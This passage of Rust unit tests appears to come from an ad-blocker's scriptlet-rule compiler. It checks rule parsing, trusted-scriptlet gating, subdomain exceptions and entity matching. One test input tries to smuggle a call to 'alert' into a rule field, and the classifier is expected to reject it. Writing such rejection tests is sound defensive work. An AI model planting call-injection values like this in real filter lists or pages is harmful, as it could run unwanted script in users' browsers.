        for line in [
            edit("example.com", r#"JSON.stringify, 0, [?.a]+={"b":1}"#),
            edit("youtube.*", r#"JSON.stringify, 0, [?.a]+={"b":1}"#),
            edit("www.youtube.com", r#"JSON.stringify, 0, [?.a]"#),
            edit(
                "www.youtube.com",
                r#"JSON.stringify, 0, [?.a]+={"b":1,"c":2}"#,
            ),
            edit("www.youtube.com", r#"JSON.stringify, 0, '[?.a]+={"b":1}'"#),
            edit("www.youtube.com", r#"JSON.stringify, x, [?.a]+={"b":1}"#),
            edit("www.youtube.com", r#"JSON.stringify, , [?.a]+={"b":1}"#),
            edit(
                "www.youtube.com",
                r#"JSON.stringify, 10000, [?.a]+={"b":1}"#,
            ),
            edit("www.youtube.com", r#"JSON..stringify, 0, [?.a]+={"b":1}"#),
            edit(
                "www.youtube.com",
                r#"JSON.stringify, 0, [?.a]+={"b":1}, extra"#,
            ),
            edit(
                "www.youtube.com",
                r#"JSON.stringify, 0, v2:$.a=call([null\,"alert"])"#,
            ),
        ] {
            assert!(matches!(classify(&line), Kind::Unsupported), "{line}");
        }
        assert!(matches!(
            classify(&edit(
                "m.youtube.com,www.youtube-nocookie.com",
                r#"JSON.parse, -1, v2:$..adSlots"#
            )),
            Kind::Rule { unknown: false, .. }
        ));
        assert!(matches!(
            classify(r#"example.com#@#+js(trusted-edit-inbound-object, JSON.stringify, 0, x)"#),
            Kind::Rule { unknown: false, .. }
        ));
    }

    #[test]
    fn youtube_s_bypass_and_xhr_rules_reach_their_scriptlets() {
        let bypass =
            "www.youtube.com##+js(trusted-prevent-dom-bypass, Node.prototype.appendChild, fetch)";
        let xhr = r"www.youtube.com##+js(no-xhr-if, /\/api\/stats\/atr\?.+?&fexp=v1%[-%0-9C]{300\,}&/ method:POST)";
        let untrusted = build(&[rule(bypass, false), rule(xhr, false)])
            .unwrap()
            .unwrap();
        assert!(!scriptlet_calls(&untrusted.script).contains("zephiumTrustedPreventDomBypass(\""));
        assert!(scriptlet_calls(&untrusted.script).contains(
            r#"zephiumNoXhrIf("/\\/api\\/stats\\/atr\\?.+?&fexp=v1%[-%0-9C]{300,}&/ method:POST")"#
        ));
        let trusted = build(&[rule(bypass, true)]).unwrap().unwrap();
        assert!(scriptlet_calls(&trusted.script)
            .contains(r#"zephiumTrustedPreventDomBypass("Node.prototype.appendChild", "fetch")"#));
    }

    #[test]
    fn rules_whose_hosts_get_no_calls_build_no_program() {
        assert!(build(&[rule("a.com##+js(no-such-scriptlet, x)", false)])
            .unwrap()
            .is_none());
    }

    /// The calls a page on `host` runs, found the way the page finds them.
    fn calls_for<'a>(program: &'a Program, host: &str) -> Option<&'a str> {
        let labels: Vec<&str> = host.split('.').collect();
        let entry = (0..labels.len())
            .map(|i| labels[i..].join("."))
            .chain(entity_keys(&labels))
            .find_map(|key| {
                program
                    .table
                    .iter()
                    .find(|(hash, _)| *hash == key_hash(&key))
                    .map(|(_, index)| *index)
            })?;
        Some(program.runs[entry].as_str())
    }

    #[test]
    fn an_excepted_subdomain_runs_none_of_its_parents_excepted_calls() {
        let program = build(&[
            rule("youtube.com##+js(set, a.b, true)", false),
            rule("youtube.com##+js(set, c.d, true)", false),
            rule("m.youtube.com#@#+js(set, a.b, true)", false),
            rule("music.youtube.com#@#+js()", false),
        ])
        .unwrap()
        .unwrap();
        let parent = calls_for(&program, "www.youtube.com").unwrap();
        assert!(parent.contains("\"a.b\"") && parent.contains("\"c.d\""));
        let mobile = calls_for(&program, "m.youtube.com").unwrap();
        assert!(!mobile.contains("\"a.b\"") && mobile.contains("\"c.d\""));
        assert_eq!(calls_for(&program, "music.youtube.com"), Some(""));
        assert_eq!(calls_for(&program, "example.com"), None);
    }

    #[test]
    fn a_stored_rule_admission_would_refuse_is_invalid() {
        for line in [
            "##+js(set, a, 1)",
            "a.b.*##+js(set, a, 1)",
            "example.com##+js(trusted-rpfr, a, b)",
            "a.com##.ad",
            &format!("a.com##+js(set, a, {})", "x".repeat(9 * 1024)),
        ] {
            assert_eq!(
                build(&[rule(line, false)]).err(),
                Some(crate::CosmeticError::InvalidPolicy),
                "{line}"
            );
        }
    }

    #[test]
    fn an_empty_entry_is_kept_only_where_it_shadows_calls() {
        let program = build(&[
            rule("youtube.com##+js(set, a.b, true)", false),
            rule("example.com#@#+js()", false),
            rule("m.youtube.com#@#+js()", false),
        ])
        .unwrap()
        .unwrap();
        let has_entry = |key: &str| program.table.iter().any(|(hash, _)| *hash == key_hash(key));
        assert!(has_entry("youtube.com") && has_entry("m.youtube.com"));
        assert!(!has_entry("example.com"));
    }

    #[test]
    fn entities_are_the_label_before_the_public_suffix() {
        let program = build(&[
            rule("youtube.*##+js(set, a.b, true)", false),
            rule("example.*##+js(set, c.d, true)", false),
            rule("example.com#@#+js()", false),
        ])
        .unwrap()
        .unwrap();
        assert!(calls_for(&program, "www.youtube.co.uk")
            .unwrap()
            .contains("\"a.b\""));
        assert!(calls_for(&program, "youtube.de")
            .unwrap()
            .contains("\"a.b\""));
        // youtube is not this host's entity: example is.
        assert!(!calls_for(&program, "youtube.example.org")
            .unwrap()
            .contains("\"a.b\""));
        // The excepted domain stops its subdomains before the entity's calls.
        assert_eq!(calls_for(&program, "m.example.com"), Some(""));
        assert!(calls_for(&program, "example.net")
            .unwrap()
            .contains("\"c.d\""));
    }
}
